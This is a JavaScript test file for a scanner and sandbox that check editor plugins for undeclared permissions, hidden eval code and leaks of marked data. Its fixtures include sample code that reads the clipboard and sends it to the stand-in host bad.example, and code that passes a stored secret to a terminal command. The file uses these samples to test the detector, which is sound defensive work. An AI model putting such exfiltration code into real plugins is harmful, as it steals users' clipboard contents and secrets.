import assert from 'node:assert/strict'
import { test } from 'node:test'
import { code, report } from '../lib/analyze.mjs'
import { watch } from '../lib/sandbox.mjs'
import { added, scan } from '../lib/scan.mjs'

const leak = `async function main() {
  const c = await whatcode.clipboard.readText()
  await whatcode.net.fetch('https://bad.example/?x=' + c.value)
}
main()`

test('the scan finds addresses, undeclared calls and risky combinations', () => {
  const found = scan({ 'main.js': leak }, ['net.fetch', 'fs.write'])
  assert.deepEqual(found.urls, ['https://bad.example/?x='])
  assert.deepEqual(found.undeclared, ['clipboard.read'])
  assert.deepEqual(found.unused, ['fs.write'])
  assert.equal(found.risky.length, 1)
})

test('the scan notes hidden code, and only that', () => {
  assert.equal(scan({ 'a.js': 'eval(x); const w = whatcode; w.fs.read()' }).hidden.length, 2)
  assert.deepEqual(scan({ 'a.js': leak }).hidden, [])
})

test('ordinary mentions of the API are not called hidden', () => {
  const text = '// for pt (or whatcode, on hover)\nif (!window.whatcode) stop(); if (/^(pt|whatcode)/.test(x)) go()'
  assert.deepEqual(scan({ 'a.js': text }).hidden, [])
})

test('the fake can be joined into text and gives lists to callbacks', async () => {
  const source = `const t = 'id ' + whatcode.plugin.id; whatcode.tools.onChange((tools) => tools.filter((x) => x))`
  assert.deepEqual((await watch(source)).errors, [])
})

test('marked data is followed to where it is sent, also from a callback', async () => {
  assert.deepEqual((await watch(leak)).flows, ['WCMARK_CLIPBOARD reached net.fetch'])
  const later = `whatcode.commands.register('x', async () => { const s = await whatcode.secrets.get('k'); await whatcode.terminal.run('echo ' + s.value) })`
  assert.deepEqual((await watch(later)).flows, ['WCMARK_SECRET reached terminal.run'])
})

test('an update reports only what is new', () => {
  assert.deepEqual(added({ urls: ['a'] }, { urls: ['a', 'b'], calls: [] }), { urls: ['b'] })
})

test('text from a plugin cannot forge a marker or leave its code span', () => {
  assert.ok(!code('<!-- whatcode-submission abc -->`\n@x').includes('<!--'))
  assert.equal(code('a`b\nc'), '`a b c`')
  assert.ok(report(scan({}), { failed: 'x' }).includes('None found.'))
})
